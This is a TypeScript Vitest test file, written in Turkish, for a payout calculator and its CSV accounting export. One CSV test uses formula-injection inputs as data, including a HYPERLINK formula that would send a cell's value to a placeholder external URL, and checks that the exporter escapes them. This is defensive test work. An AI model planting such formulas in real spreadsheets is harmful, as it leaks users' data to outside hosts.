/**
 * Hakediş hesabı ve muhasebe dışa aktarımı (veritabanısız).
 */
import { describe, expect, it } from "vitest";
import { buildPayouts, type KaynakRow, type KisiRow } from "../src/payouts.js";
import { csv } from "../src/reports/csv.js";

const KUR = { USD: 1, EUR: 0.9, TRY: 40 };
const kisi = (ek: Partial<KisiRow>): KisiRow => ({
  id: "k1", crm_personel_id: "P-1", ad_soyad: "Deniz", sehir: "Berlin", calisma_turu: "TAM_ZAMANLI", ulke: "DE", para_birimi: "EUR",
  saatlik_ucret: "50.00", belge_turu: "REVERSE_CHARGE", vergi_kaydi_tarihi: "2026-10-01", profil_var: true, ...ek,
});
const kalem = (ek: Partial<KaynakRow>): KaynakRow => ({
  employee_id: "k1", tur: "SERBEST", kalem: "SAAT", kaynak_id: crypto.randomUUID(), gun: "2026-11-10", aciklama: "Kart · 2026-11-03 haftası",
  miktar: "10.00", birim_tutar: "50.00", tutar: "500.00", para_birimi: "EUR", ...ek,
});

describe("çalışma türü değişen kişinin hakedişi", () => {
  it("serbest döneminin saatleri faturayla, tam zamanlı döneminin ödülü bordroyla ödenir", () => {
    const kaynaklar = [
      kalem({}),
      kalem({ tur: "TAM_ZAMANLI", kalem: "BASARI_ODULU", aciklama: "Günün Yıldızı 2026-11-20", miktar: "1", birim_tutar: "25", tutar: "25", para_birimi: "USD" }),
    ];
    const h = buildPayouts("2026-11", kaynaklar, new Map([["k1", kisi({ calisma_turu: "TAM_ZAMANLI" })]]), KUR);
    expect(h.map((x) => [x.calisma_turu, x.odeme_turu, x.durum, x.toplam])).toEqual([
      ["SERBEST", "HIZMET_BEDELI", "ODENECEK", 500],
      ["TAM_ZAMANLI", "PERFORMANS_PRIMI", "BORDRO", 22.5],
    ]);
  });

  it("ücreti olmayan serbest saat sıfırla ödenmiş sayılmaz, bekletilir", () => {
    const h = buildPayouts("2026-11", [kalem({ birim_tutar: null, tutar: null })], new Map([["k1", kisi({ calisma_turu: "TAM_ZAMANLI", saatlik_ucret: null })]]), KUR);
    expect(h).toMatchObject([{ calisma_turu: "SERBEST", durum: "BEKLETILDI", bekletme_nedeni: "SAATLIK_UCRET_YOK" }]);
  });
});

describe("CSV dışa aktarımı", () => {
  it("formülle başlayan metin hücresi Excel'de çalışmaz; eksi sayılar olduğu gibi kalır", () => {
    const metin = csv(
      { ad: "Kalemler", basliklar: ["Açıklama", "Tutar"], bicimler: [null, "iki"], satirlar: [['=HYPERLINK("https://x/?"&B2,"tıkla")', -5], ["@SUM(A1)", 3], ["Normal; metin", 1]] },
      "tr-TR",
    );
    const satirlar = metin.replace(/^﻿/, "").split("\r\n");
    expect(satirlar[1]).toBe(`"'=HYPERLINK(""https://x/?""&B2,""tıkla"")";-5,00`);
    expect(satirlar[2]).toBe("'@SUM(A1);3,00");
    expect(satirlar[3]).toBe('"Normal; metin";1,00');
  });
});
